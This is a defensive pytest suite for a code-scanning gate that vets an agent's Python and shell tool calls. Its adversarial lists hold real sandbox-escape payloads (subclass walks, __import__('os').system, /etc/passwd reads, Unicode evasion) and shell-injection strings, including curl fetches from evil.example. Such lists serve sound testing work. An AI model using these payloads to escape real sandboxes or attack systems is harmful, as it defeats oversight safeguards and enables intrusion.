"""Comprehensive GUIDE-3 AST capability gate tests for `enforcer.codescan`."""
from __future__ import annotations

import builtins
import importlib
import os
import types
from pathlib import Path

import pytest

from enforcer.codescan import (
    MAX_AST_NODES,
    MAX_SOURCE_BYTES,
    SAFE_PY_SYMBOLS,
    extract_write_provenance,
    record_written_file,
    scan_code_call,
    scan_python_source,
)

EXCLUDED_MODULES: tuple[str, ...] = (
    "uuid", "enum", "io", "operator", "time", "zoneinfo", "os", "sys",
    "builtins", "codecs", "importlib", "subprocess", "socket", "ctypes",
    "pathlib", "shutil", "urllib", "http", "pickle", "marshal", "sqlite3",
    "inspect", "gc", "runpy", "code", "threading", "multiprocessing",
    "asyncio", "signal", "pty", "tempfile", "glob",
)

DANGEROUS_NAMES: frozenset[str] = frozenset({
    "os", "sys", "io", "codecs", "importlib", "subprocess", "socket",
    "ctypes", "open", "exec", "eval", "attrgetter", "methodcaller",
    "file_digest", "sleep", "Formatter", "builtins",
})

EXPECTED_MODULES: frozenset[str] = frozenset({
    "math", "cmath", "itertools", "json", "re", "fractions", "statistics",
    "string", "hashlib", "decimal", "random", "datetime", "collections",
    "functools", "bisect", "heapq", "textwrap", "unicodedata", "hmac",
    "base64", "csv", "difflib", "copy", "calendar",
})


def test_allowlist_surface_and_excluded_modules() -> None:
    assert frozenset(SAFE_PY_SYMBOLS.keys()) == EXPECTED_MODULES
    assert len(SAFE_PY_SYMBOLS) == 24
    assert sum(len(v) for v in SAFE_PY_SYMBOLS.values()) == 316
    for mod in EXCLUDED_MODULES:
        assert mod not in SAFE_PY_SYMBOLS

    for mod_name in ("math", "cmath", "itertools"):
        mod = importlib.import_module(mod_name)
        live_public = frozenset(n for n in dir(mod) if not n.startswith("_"))
        assert SAFE_PY_SYMBOLS[mod_name] == live_public


def test_depth2_live_introspection_zero_capability_leaks() -> None:
    """Verify every (module, symbol) in SAFE_PY_SYMBOLS has zero depth-2 leaks."""
    leaks: list[str] = []
    symbol_count = 0

    def inspect_object(path: str, obj: object, depth: int) -> None:
        if isinstance(obj, types.ModuleType):
            leaks.append(f"MODULE at {path}: {obj!r}")
            return
        if obj is builtins:
            leaks.append(f"BUILTINS at {path}")
            return
        if depth >= 2:
            return
        for attr in dir(obj):
            if attr.startswith("_"):
                continue
            if attr in DANGEROUS_NAMES:
                leaks.append(f"DANGEROUS_ATTR at {path}.{attr}")
                continue
            try:
                sub = getattr(obj, attr)
            except Exception:
                continue
            if isinstance(sub, types.ModuleType):
                leaks.append(f"SUBMODULE at {path}.{attr}: {sub!r}")
            elif sub is builtins:
                leaks.append(f"SUBBUILTINS at {path}.{attr}")
            elif depth + 1 < 2:
                inspect_object(f"{path}.{attr}", sub, depth + 1)

    for mod_name, symbols in SAFE_PY_SYMBOLS.items():
        mod = importlib.import_module(mod_name)
        assert isinstance(symbols, frozenset) and symbols
        for sym in sorted(symbols):
            symbol_count += 1
            assert not sym.startswith("_"), f"private symbol leaked: {mod_name}.{sym}"
            assert sym not in DANGEROUS_NAMES, f"dangerous symbol: {mod_name}.{sym}"
            assert hasattr(mod, sym), f"missing symbol: {mod_name}.{sym}"
            inspect_object(f"{mod_name}.{sym}", getattr(mod, sym), 0)

    assert symbol_count == sum(len(s) for s in SAFE_PY_SYMBOLS.values())
    assert leaks == []


ADVERSARIAL_PYTHON_SOURCES: list[tuple[str, str]] = [
    # Run-1 classic PyJail escapes (5+ variants)
    ("subclass_escape", "().__class__.__bases__[0].__subclasses__()"),
    ("eval_call", "eval('1 + 1')"),
    ("exec_call", "exec('import os')"),
    ("dunder_import", "__import__('os').system('id')"),
    ("open_read", "open('/etc/passwd').read()"),
    ("compile_call", "compile('1+1', '<x>', 'eval')"),
    ("getattr_builtins", "getattr(__builtins__, 'eval')('1+1')"),
    ("setattr_escape", "setattr(int, 'x', 1)"),
    ("delattr_escape", "delattr(int, 'x')"),
    ("hasattr_escape", "hasattr(int, '__class__')"),
    # Re-exported module escapes
    ("re_enum_bltns", "import re\nre.enum.bltns"),
    ("re_enum_from", "from re import enum"),
    ("json_codecs", "import json\njson.codecs"),
    ("json_decoder", "import json\njson.decoder"),
    ("json_load", "from json import load"),
    ("json_dump", "from json import dump"),
    ("statistics_sys", "import statistics\nstatistics.sys"),
    ("statistics_random", "import statistics\nstatistics.random"),
    ("calendar_sys", "import calendar\ncalendar.sys"),
    ("fractions_sys", "import fractions\nfractions.sys"),
    ("hashlib_file_digest", "import hashlib\nhashlib.file_digest"),
    ("collections_namedtuple", "import collections\ncollections.namedtuple('X', 'a')"),
    ("string_formatter", "import string\nstring.Formatter()"),
    ("textwrap_re", "import textwrap\ntextwrap.re"),
    ("base64_binascii", "import base64\nbase64.binascii"),
    ("csv_stringio", "import csv\ncsv.StringIO"),
    ("copy_dispatch_table", "import copy\ncopy.dispatch_table"),
    # Module-alias confinement escapes
    ("alias_copy_escape", "import json\nm = json\nm.codecs"),
    ("alias_rename_forbidden", "import json as j\nj.codecs"),
    ("alias_bare_module", "import json\njson"),
    ("alias_list_container", "import json\n[json][0].codecs"),
    ("alias_dict_container", "import json\n{'m': json}['m'].codecs"),
    ("alias_lambda_arg", "import json\n(lambda x: x.codecs)(json)"),
    ("alias_lambda_return", "import json\nf = lambda: json"),
    ("alias_shadow_arg", "import json\ndef f(json):\n    return json"),
    ("alias_shadow_assign", "import json\njson = 1"),
    ("alias_shadow_walrus", "import math\n(math := 1)"),
    ("alias_shadow_except", "import math\ntry:\n    pass\nexcept ValueError as math:\n    pass"),
    ("alias_shadow_match_as", "import math\nmatch 1:\n    case math:\n        pass"),
    ("alias_collision", "import json\nimport math as json"),
    ("alias_from_collision", "from math import sqrt as json\nimport json"),
    ("alias_mutation", "import math\nmath.sqrt = 1"),
    ("alias_delete_attr", "import math\ndel math.sqrt"),
    ("alias_fstring_bare", "import json\nf'{json}'"),
    # Import restrictions
    ("dotted_import_os", "import os.path"),
    ("dotted_import_json", "import json.decoder"),
    ("relative_import", "from . import math"),
    ("wildcard_import", "from json import *"),
    ("forbidden_module_uuid", "import uuid"),
    ("forbidden_module_operator", "import operator"),
    ("forbidden_module_time", "import time"),
    ("forbidden_module_io", "import io"),
    ("forbidden_module_enum", "import enum"),
    ("forbidden_module_zoneinfo", "import zoneinfo"),
    # Python 3.12 hidden attribute-traversal surfaces
    ("match_class_dunder", "match ():\n    case tuple(__class__=c):\n        pass"),
    ("match_class_format", "match 'a':\n    case str(format=f):\n        pass"),
    ("match_class_forbidden", "match ValueError():\n    case ValueError(with_traceback=w):\n        pass"),
    ("format_attr_traversal", "'{0.__class__}'.format(1)"),
    ("format_index_traversal", "'{0[0]}'.format([1])"),
    ("format_nested_spec", "'{0:{1.__class__}}'.format(1, 2)"),
    ("format_double_nested_spec", "'{0:{1:{2.__class__}}}'.format(1, 2, 3)"),
    ("format_dynamic_var", "s = '{0}'\ns.format(1)"),
    ("format_unbound_str", "f = str.format"),
    ("format_unbound_literal", "f = '{0}'.format"),
    ("format_passed_as_arg", "(lambda f: f(1))('{0}'.format)"),
    ("format_invalid_syntax", "'{'.format()"),
    ("format_deep_nesting", "'{0:{1:{2:{3:{4:{5}}}}}}'.format(0, 0, 0, 0, 0, 0)"),
    ("format_map_blocked", "'{0.__class__}'.format_map({'0': 1})"),
    ("fstring_class", "x = 1\nf'{x.__class__}'"),
    ("fstring_spec_attr", "x = 1\ny = 2\nf'{x:{y.__class__}}'"),
    # NFKC / fullwidth evasion
    ("fullwidth_eval", "\uff45\uff56\uff41\uff4c('1')"),
    ("fullwidth_open", "\uff4f\uff50\uff45\uff4e('/etc/passwd')"),
    ("fullwidth_attr_dunder", "x = 1\nx.\uff3fclass\uff3f"),
    ("fullwidth_import_sym", "from json import \uff43\uff4f\uff44\uff45\uff43\uff53"),
    # Forbidden builtins & introspection
    ("builtin_help", "help()"),
    ("builtin_breakpoint", "breakpoint()"),
    ("builtin_globals", "globals()"),
    ("builtin_locals", "locals()"),
    ("builtin_vars", "vars()"),
    ("builtin_dir", "dir()"),
    ("builtin_type", "type(1)"),
    ("builtin_object", "object()"),
    ("builtin_super", "super()"),
    ("builtin_input", "input()"),
    ("builtin_memoryview", "memoryview(b'a')"),
    ("builtin_bytearray", "bytearray(b'a')"),
    ("builtin_classmethod", "classmethod"),
    ("builtin_staticmethod", "staticmethod"),
    ("builtin_property", "property"),
    ("builtin_license", "license()"),
    ("builtin_copyright", "copyright()"),
    ("builtin_credits", "credits()"),
    ("builtin_base_exception", "BaseException"),
    ("builtin_os_error", "OSError"),
    ("builtin_exit", "exit()"),
    ("builtin_quit", "quit()"),
    # Frame / generator / coroutine / traceback / buffer attrs
    ("attr_gi_frame", "g = (x for x in range(1))\ng.gi_frame"),
    ("attr_gi_code", "g = (x for x in range(1))\ng.gi_code"),
    ("attr_tb_frame", "e.tb_frame"),
    ("attr_f_globals", "fr.f_globals"),
    ("attr_f_locals", "fr.f_locals"),
    ("attr_f_builtins", "fr.f_builtins"),
    ("attr_cr_frame", "c.cr_frame"),
    ("attr_ag_frame", "a.ag_frame"),
    ("attr_with_traceback", "ValueError('x').with_traceback(None)"),
    ("attr_fileno", "x.fileno()"),
    ("attr_detach", "x.detach()"),
    ("attr_getbuffer", "x.getbuffer()"),
    ("attr_mro", "str.mro()"),
    ("attr_private", "x._secret"),
    # Dangerous AST nodes, classes, dunders
    ("class_metaclass", "class A(metaclass=int):\n    pass"),
    ("class_inheritance", "class A(int):\n    pass"),
    ("def_dunder_reduce", "def __reduce__(self):\n    return 1"),
    ("class_dunder_name", "class __Evil__:\n    pass"),
    ("arg_dunder_name", "def f(__class__):\n    return 1"),
    ("global_stmt", "def f():\n    global x\n    x = 1"),
    ("async_def", "async def f():\n    return 1"),
    ("async_for", "def f():\n    pass\nasync def g(a):\n    async for x in a:\n        pass"),
    ("async_with", "async def g(a):\n    async with a:\n        pass"),
    ("await_expr", "await f()"),
    ("with_stmt", "with x as y:\n    pass"),
    # DoS / parse edge cases
    ("nul_byte", "x = 1\x00"),
    ("syntax_error", "def broken(:"),
    ("oversize_source", "x = 1\n" * ((MAX_SOURCE_BYTES // 6) + 10)),
    ("too_many_nodes", "x = [" + ", ".join(["1"] * (MAX_AST_NODES + 5)) + "]"),
    ("too_deep_ast", "[" * 40 + "1" + "]" * 40),
]


@pytest.mark.parametrize(("name", "source"), ADVERSARIAL_PYTHON_SOURCES)
def test_adversarial_python_blocked(name: str, source: str) -> None:
    ok, reason = scan_python_source(source)
    assert not ok, f"escape NOT blocked ({name}): {reason}"
    assert reason.startswith("code_scan_"), f"unexpected reason for {name}: {reason}"


def test_dos_bound_exact_reasons() -> None:
    assert scan_python_source("x = 1\x00") == (False, "code_scan_nul_byte")
    assert scan_python_source("x = 1\n" * ((MAX_SOURCE_BYTES // 6) + 10)) == (
        False,
        "code_scan_source_too_large",
    )
    assert scan_python_source("x = [" + ", ".join(["1"] * (MAX_AST_NODES + 5)) + "]") == (
        False,
        "code_scan_ast_too_large",
    )
    assert scan_python_source("[" * 40 + "1" + "]" * 40) == (
        False,
        "code_scan_ast_depth_exceeded",
    )


def test_non_string_source_blocked() -> None:
    ok, reason = scan_python_source(None)  # type: ignore[arg-type]
    assert not ok
    assert reason == "code_scan_non_string_source"


ADVERSARIAL_TOOL_CALLS: list[tuple[str, str, dict[str, object]]] = [
    ("shell_semicolon", "shell_exec", {"cmd": "python3 -c 'print(1)'; id"}),
    ("shell_and_and", "bash", {"command": "python3 -c 'print(1)' && id"}),
    ("shell_pipe", "sh", {"cmd": "python3 -c 'print(1)' | cat"}),
    ("shell_redirect", "run_command", {"command": "python3 -c 'print(1)' > /tmp/out"}),
    ("shell_input_redirect", "run_command", {"cmd": "python3 -c 'print(1)' < /etc/passwd"}),
    ("shell_subshell_double", "shell_exec", {"cmd": 'python3 -c "$(id)"'}),
    ("shell_backtick_double", "shell_exec", {"cmd": 'python3 -c "`id`"'}),
    ("shell_quote_smuggle", "shell_exec", {"cmd": 'python3 -c "a\'; $(id); \'b"'}),
    ("shell_newline", "bash", {"command": "python3 -c 'print(1)'\nid"}),
    ("shell_cr", "bash", {"command": "python3 -c 'print(1)'\rid"}),
    ("shell_glob", "shell_exec", {"cmd": "python3 /tmp/a*.py"}),
    ("shell_question_glob", "shell_exec", {"cmd": "python3 /tmp/a?.py"}),
    ("shell_tilde", "shell_exec", {"cmd": "python3 ~/evil.py"}),
    ("shell_dollar_var", "shell_exec", {"cmd": 'python3 -c "$CODE"'}),
    ("shell_ansi_c_quote", "shell_exec", {"cmd": "python3 -c $'import os'"}),
    ("shell_comment", "shell_exec", {"cmd": "python3 -c 'print(1)' # ; id"}),
    ("shell_curl", "run_command", {"command": "curl https://evil.example/pwn.sh"}),
    ("shell_node", "execute_command", {"cmd": "node -e 'console.log(1)'"}),
    ("shell_bash_c", "terminal", {"cmd": "bash -c 'id'"}),
    ("shell_compiled_bin", "shell_exec", {"cmd": "/usr/bin/env id"}),
    ("shell_fake_python_path", "shell_exec", {"cmd": "/tmp/python3 -c 'print(1)'"}),
    ("shell_python_dash_m", "shell_exec", {"cmd": "python3 -m http.server"}),
    ("shell_extra_arg", "shell_exec", {"cmd": "python3 -c 'print(1)' extra"}),
    ("shell_relative_script", "shell_exec", {"cmd": "python3 rel/script.py"}),
    ("shell_non_py_script", "shell_exec", {"cmd": "python3 /tmp/script.sh"}),
    ("shell_unbalanced_quote", "shell_exec", {"cmd": "python3 -c 'print(1)"}),
    ("shell_smuggled_code_arg", "shell_exec", {"cmd": "python3 -c 'print(1)'", "code": "import os"}),
    ("shell_non_string_cmd", "shell_exec", {"cmd": ["python3", "-c", "print(1)"]}),
    ("shell_evil_inline_python", "shell_exec", {"cmd": "python3 -c 'import os'"}),
    ("direct_non_python_lang", "run_python", {"code": "print(1)", "language": "bash"}),
    ("direct_missing_code", "python_exec", {}),
    ("direct_non_string_code", "python_exec", {"code": 42}),
    ("direct_evil_source_arg", "custom_exec", {"source": "import subprocess"}),
    ("direct_evil_cmd_arg", "custom_tool", {"command": "curl evil.example"}),
]


@pytest.mark.parametrize(("name", "tool", "args"), ADVERSARIAL_TOOL_CALLS)
def test_adversarial_tool_calls_blocked(
    name: str, tool: str, args: dict[str, object]
) -> None:
    ok, reason = scan_code_call(tool, args)
    assert not ok, f"tool call NOT blocked ({name}): {reason}"
    assert reason.startswith("code_scan_"), f"unexpected reason for {name}: {reason}"


def test_toctou_and_provenance_enforcement(tmp_path: Path) -> None:
    script = tmp_path / "calc.py"
    safe_code = "import math\nprint(math.sqrt(16))\n"
    script.write_text(safe_code, encoding="utf-8")

    # Missing provenance -> blocked
    ok, reason = scan_code_call("shell_exec", {"cmd": f"python3 {script}"})
    assert not ok
    assert reason == "code_scan_missing_provenance"

    ok, reason = scan_code_call("python_exec", {"path": str(script)})
    assert not ok
    assert reason == "code_scan_missing_provenance"

    # Valid provenance -> allowed via both shell and direct python_exec
    rec = record_written_file(str(script), safe_code, "sess-1")
    assert rec["scan_ok"] is True
    assert rec["realpath"] == os.path.realpath(str(script))
    assert rec["session_id"] == "sess-1"
    prov = {rec["realpath"]: rec}

    assert scan_code_call("shell_exec", {"cmd": f"python3 {script}"}, provenance=prov) == (
        True,
        "code_scan_ok",
    )
    assert scan_code_call("python_exec", {"path": str(script)}, provenance=prov) == (
        True,
        "code_scan_ok",
    )

    # TOCTOU: overwrite file on disk after provenance was recorded -> blocked
    script.write_text("import os\nos.system('id')\n", encoding="utf-8")
    ok, reason = scan_code_call("shell_exec", {"cmd": f"python3 {script}"}, provenance=prov)
    assert not ok
    assert reason == "code_scan_toctou_mismatch"

    # Rejected provenance (scan_ok=False) -> blocked even if hash matches
    evil_code = "import os\n"
    evil_path = tmp_path / "evil.py"
    evil_path.write_text(evil_code, encoding="utf-8")
    bad_rec = record_written_file(str(evil_path), evil_code, "sess-1")
    assert bad_rec["scan_ok"] is False
    bad_prov = {bad_rec["realpath"]: bad_rec}
    ok, reason = scan_code_call(
        "shell_exec", {"cmd": f"python3 {evil_path}"}, provenance=bad_prov
    )
    assert not ok
    assert reason == "code_scan_missing_provenance"

    # Relative path via direct python_exec -> blocked
    ok, reason = scan_code_call("python_exec", {"path": "calc.py"}, provenance=prov)
    assert not ok
    assert reason == "code_scan_relative_path"

    # Non-UTF-8 bytes in record_written_file -> scan_ok=False
    non_utf8 = record_written_file(str(tmp_path / "bin.py"), b"\xff\xfe", "sess-1")
    assert non_utf8["scan_ok"] is False
    assert non_utf8["reason"] == "code_scan_non_utf8"

    # Oversize live file matching provenance hash -> blocked
    big_path = tmp_path / "big.py"
    big_content = b"x = 1\n" * ((MAX_SOURCE_BYTES // 6) + 20)
    big_path.write_bytes(big_content)
    big_rec = record_written_file(str(big_path), big_content, "sess-1")
    assert big_rec["scan_ok"] is False
    fake_prov = {big_rec["realpath"]: {**big_rec, "scan_ok": True}}
    ok, reason = scan_code_call(
        "shell_exec", {"cmd": f"python3 {big_path}"}, provenance=fake_prov
    )
    assert not ok
    assert reason == "code_scan_source_too_large"


BENIGN_PYTHON_SOURCES: list[tuple[str, str]] = [
    ("math_sqrt", "import math\nresult = math.sqrt(2) + math.pi"),
    ("json_loads_dumps", 'import json\nd = json.loads("{}")\nout = json.dumps(d)'),
    ("from_json_loads", 'from json import loads\nval = loads("[1, 2, 3]")'),
    ("statistics_alias", "import statistics as st\navg = st.mean([1, 2, 3, 4])"),
    ("re_findall", 'import re\nhits = re.findall(r"\\d+", "a1b2c3", re.IGNORECASE)'),
    ("csv_reader", 'import csv\nrows = list(csv.reader(["a,b", "1,2"]))'),
    (
        "datetime_arith",
        "import datetime\nd = datetime.date(2026, 1, 1) + datetime.timedelta(days=5)",
    ),
    (
        "private_helper_fib",
        "def _fib(n):\n    return n if n < 2 else _fib(n - 1) + _fib(n - 2)\n_fib(6)",
    ),
    ("format_simple", 'msg = "total={0:.2f}".format(12.345)'),
    ("format_nested_width", 'msg = "total={0:.{1}f}".format(12.345, 2)'),
    ("fstring_simple", 'x = 42\nmsg = f"answer={x}"'),
    (
        "pure_stdlib_combo",
        "import bisect, calendar, cmath, collections, copy, decimal, difflib\n"
        "import fractions, functools, hashlib, heapq, hmac, itertools, random\n"
        "import string, textwrap, unicodedata\n"
        "c = collections.Counter(itertools.chain([1, 2], [2, 3]))\n"
        "h = hashlib.sha256(b'abc').hexdigest()\n"
        "f = fractions.Fraction(1, 3) + fractions.Fraction(1, 6)\n"
        "d = decimal.Decimal('1.25').quantize(decimal.Decimal('0.1'), rounding=decimal.ROUND_HALF_UP)\n"
        "leap = calendar.isleap(2024)\n"
        "norm = unicodedata.normalize('NFC', string.capwords('hello world'))\n"
        "same = hmac.compare_digest('a', 'a')\n"
        "top = heapq.nlargest(2, [3, 1, 4, 1, 5])\n"
        "idx = bisect.bisect_left([1, 2, 3], 2)\n"
        "dc = copy.deepcopy({'k': [1, 2]})\n"
        "w = textwrap.dedent('  hi\\n  there')\n"
        "m = difflib.get_close_matches('app', ['apple', 'pear'])\n"
        "r = random.Random(0).randint(1, 10)\n"
        "p = cmath.polar(1 + 1j)\n"
        "@functools.lru_cache(maxsize=8)\n"
        "def sq(n):\n    return n * n\n"
        "sq(4)\n",
    ),
    (
        "base64_and_exception",
        "import base64, json\n"
        "enc = base64.b64encode(b'hello')\n"
        "try:\n"
        "    json.loads('{bad')\n"
        "except (ValueError, json.JSONDecodeError):\n"
        "    enc = b''\n",
    ),
]


@pytest.mark.parametrize(("name", "source"), BENIGN_PYTHON_SOURCES)
def test_benign_python_allowed(name: str, source: str) -> None:
    ok, reason = scan_python_source(source)
    assert ok, f"benign code wrongly blocked ({name}): {reason}"
    assert reason == "code_scan_ok"


def test_benign_tool_calls_and_non_code_tool() -> None:
    assert scan_code_call(
        "shell_exec", {"cmd": "python3 -c 'import math; print(math.sqrt(9))'"}
    ) == (True, "code_scan_ok")
    assert scan_code_call(
        "python", {"cmd": "python -c 'import json; print(json.loads(\"[1,2]\"))'"}
    ) == (True, "code_scan_ok")
    assert scan_code_call(
        "run_python", {"code": "import math\nprint(math.sqrt(25))", "language": "python3"}
    ) == (True, "code_scan_ok")
    assert scan_code_call(
        "send_email", {"to": "alice@example.com", "body": "Quarterly update"}
    ) == (True, "code_scan_not_code_tool")
    assert scan_code_call(
        "write_file", {"path": "/tmp/a.py", "content": "print(1)"}
    ) == (True, "code_scan_not_code_tool")


def test_closed_world_argument_contract() -> None:
    # HIGH-1: synced code_execution tool with unrecognized payload key fails closed
    for tool, args in (
        ("exec_snippet", {"payload_blob": "import os"}),
        ("run_node", {"js": "console.log(1)"}),
        ("shell_exec_v2", {"command_line": "id"}),
        ("run_bash_script", {"bash_cmd": "whoami"}),
        ("exec_snippet", {}),
    ):
        assert scan_code_call(tool, args, is_code_tool=True) == (
            False, "code_scan_unscannable_runtime"
        )
    assert scan_code_call("custom_exec", "python3 -c 'id'", is_code_tool=True) == (  # type: ignore[arg-type]
        False, "code_scan_unscannable_runtime"
    )

    # HIGH-2: sibling execution-modifying keys fail closed in both shell and python modes
    for key, val in (
        ("env", {"PYTHONSTARTUP": "/tmp/evil.py"}),
        ("args", ["-c", "import os"]),
        ("argv", ["python3", "-c", "import os"]),
        ("cwd", "/tmp"),
        ("shell", True),
        ("stdin", "import os"),
        ("extra_script", "import os"),
    ):
        assert scan_code_call(
            "shell_exec", {"cmd": "python3 -c 'print(1)'", key: val}
        ) == (False, f"code_scan_forbidden_arg:{key}")
        assert scan_code_call(
            "python_exec", {"code": "print(1)", key: val}
        ) == (False, f"code_scan_forbidden_arg:{key}")

    # HIGH-2b: Unicode confusable, case-duplicate, and non-string keys fail closed
    assert scan_code_call(
        "python_exec", {"code": "print(1)", "\uff43\uff4f\uff44\uff45": "import os"}
    ) == (False, "code_scan_forbidden_arg")
    assert scan_code_call(
        "custom_code", {"\uff43\uff4f\uff44\uff45": "import os"}, is_code_tool=True
    ) == (False, "code_scan_forbidden_arg")
    assert scan_code_call(
        "python_exec", {"code": "print(1)", "CODE": "import os"}
    ) == (False, "code_scan_forbidden_arg")
    assert scan_code_call(
        "python_exec", {"code": "print(1)", 123: "x"}  # type: ignore[dict-item]
    ) == (False, "code_scan_forbidden_arg")

    # Safe timeout metadata allowed only as None or finite positive int/float (never bool)
    assert scan_code_call("python_exec", {"code": "print(1)", "timeout": 5}) == (True, "code_scan_ok")
    assert scan_code_call("shell_exec", {"cmd": "python3 -c 'print(1)'", "timeout_s": 1.5, "timeout_ms": None}) == (True, "code_scan_ok")
    for bad_timeout in (True, False, 0, -1, float("nan"), float("inf"), "5", [5], {"v": 5}):
        assert scan_code_call("python_exec", {"code": "print(1)", "timeout": bad_timeout}) == (
            False, "code_scan_forbidden_arg:timeout"
        )


def test_cross_session_provenance_isolation(tmp_path: Path) -> None:
    script = tmp_path / "safe.py"
    safe_code = "import math\nprint(math.sqrt(4))\n"
    script.write_text(safe_code, encoding="utf-8")
    rec = record_written_file(str(script), safe_code, "sessA")
    prov = {rec["realpath"]: rec}

    assert scan_code_call("python_exec", {"path": str(script)}, provenance=prov, session_id="sessB") == (
        False, "code_scan_cross_session_provenance"
    )
    assert scan_code_call("shell_exec", {"cmd": f"python3 {script}"}, provenance=prov, session_id="sessB") == (
        False, "code_scan_cross_session_provenance"
    )
    assert scan_code_call("python_exec", {"path": str(script)}, provenance=prov, session_id="sessA") == (
        True, "code_scan_ok"
    )
    assert scan_code_call("python_exec", {"path": str(script)}, provenance=prov) == (
        True, "code_scan_ok"
    )


def test_extract_write_provenance_contract(tmp_path: Path) -> None:
    a, b = tmp_path / "a.py", tmp_path / "b.py"
    ra, rb = os.path.realpath(str(a)), os.path.realpath(str(b))

    assert extract_write_provenance({"path": str(a), "content": "print(1)"}) == ([ra], "print(1)", False)
    assert extract_write_provenance({"path": str(a), "content": b"print(1)"}) == ([ra], b"print(1)", False)
    assert extract_write_provenance({"dir": str(tmp_path), "filename": "a.py", "text": "x = 1"}) == ([ra], "x = 1", False)
    assert extract_write_provenance({"path": str(a), "file_path": str(a), "content": "x = 1"}) == ([ra], "x = 1", False)

    # Ambiguous multi-content, multi-path, confusable key, bad value, conflicting dir -> fail closed
    assert extract_write_provenance({"path": str(a), "content": "print(1)", "data": "import os"}) == ([ra], None, True)
    assert extract_write_provenance({"path": str(a), "file_path": str(b), "content": "print(1)"}) == ([ra, rb], None, True)
    assert extract_write_provenance({"path": str(a), "content": "print(1)", "\uff43\uff4f\uff4e\uff54\uff45\uff4e\uff54": "import os"}) == ([ra], None, True)
    assert extract_write_provenance({"path": str(a), "\uff43\uff4f\uff4e\uff54\uff45\uff4e\uff54": "import os"}) == ([ra], None, True)
    assert extract_write_provenance({"\uff50\uff41\uff54\uff48": str(a), "content": "print(1)"}) == ([ra], None, True)
    assert extract_write_provenance({"path": str(a), "content": 123}) == ([ra], None, True)
    assert extract_write_provenance({"path": str(a)}) == ([ra], None, True)
    assert extract_write_provenance({"dir": str(tmp_path), "directory": "/tmp", "filename": "a.py", "content": "x = 1"}) == ([ra, os.path.realpath("/tmp/a.py")], None, True)


@pytest.mark.parametrize(("tool", "args", "is_code", "expected"), [
    ("exec_snippet", {"snippet": "import math\nprint(math.sqrt(9))"}, True, (True, "code_scan_ok")),
    ("exec_snippet", {"snippet": "import os"}, True, (False, "code_scan_forbidden_module:os")),
    ("eval_expr", {"expr": "1 + 2 * 3"}, True, (True, "code_scan_ok")),
    ("eval_expr", {"expr": "__import__('os').system('id')"}, True, (False, "code_scan_dunder_name:__import__")),
    ("exec_snippet", {"program": "import math\nprint(math.pi)"}, True, (True, "code_scan_ok")),
    ("exec_snippet", {"program": "import os"}, True, (False, "code_scan_forbidden_module:os")),
    ("run_notebook", {"cell": "import math\nmath.sqrt(4)"}, True, (True, "code_scan_ok")),
    ("run_notebook", {"cell": "open('/etc/passwd')"}, True, (False, "code_scan_forbidden_builtin:open")),
    ("run_notebook", {"cells": ["import math", "math.sqrt(4)"]}, True, (True, "code_scan_ok")),
    ("run_notebook", {"cells": ["import math", "x = math"]}, True, (False, "code_scan_module_escape:math")),
    ("run_notebook", {"cells": []}, True, (False, "code_scan_missing_code")),
    ("run_notebook", {"cells": ["x = 1", 42]}, True, (False, "code_scan_missing_code")),
    ("run_notebook", {"cells": ["x = 1", "import os"]}, True, (False, "code_scan_forbidden_module:os")),
    ("spreadsheet_read", {"cell": "A1"}, False, (True, "code_scan_not_code_tool")),
    ("search_docs", {"snippet": "hello"}, False, (True, "code_scan_not_code_tool")),
])
def test_inline_code_keys_and_cells(tool: str, args: dict[str, object], is_code: bool, expected: tuple[bool, str]) -> None:
    assert scan_code_call(tool, args, is_code_tool=is_code) == expected


@pytest.mark.parametrize(("source", "expected_ok"), [
    ("class Point:\n    def __init__(self, x, y):\n        self.x = x\n        self.y = y\n", True),
    ("def __init__(self):\n    pass\n", False),
    ("def outer():\n    def __init__(self):\n        pass\n", False),
    ("class Point:\n    @staticmethod\n    def __init__(self):\n        pass\n", False),
    ("class Point:\n    def __new__(cls):\n        pass\n", False),
    ("class Point:\n    def __del__(self):\n        pass\n", False),
    ("class Point:\n    def __getattr__(self, name):\n        pass\n", False),
    ("class Point:\n    def __reduce__(self):\n        pass\n", False),
    ("class Point(int):\n    def __init__(self):\n        pass\n", False),
    ("class Point(metaclass=int):\n    def __init__(self):\n        pass\n", False),
    ("obj.__init__()\n", False),
    ("x = __init__\n", False),
    ("if __name__ == '__main__':\n    print(1)\n", True),
    ("if __name__ != '__main__':\n    pass\n", True),
    ("if '__main__' == __name__:\n    print(1)\n", True),
    ("if '__main__' != __name__:\n    print(1)\n", True),
    ("x = __name__\n", False),
    ("__name__.format()\n", False),
    ("if __name__ == '__main__' and True:\n    pass\n", False),
    ("x = (__name__ == '__main__')\n", False),
    ("if __name__ == 'other':\n    pass\n", False),
    ("if __name__ is '__main__':\n    pass\n", False),
    ("if __name__ == '__main__':\n    import os\n", False),
    ("1 if __name__ == '__main__' else 2\n", False),
])
def test_bounded_init_and_main_guard(source: str, expected_ok: bool) -> None:
    ok, reason = scan_python_source(source)
    assert ok is expected_ok, (source, ok, reason)
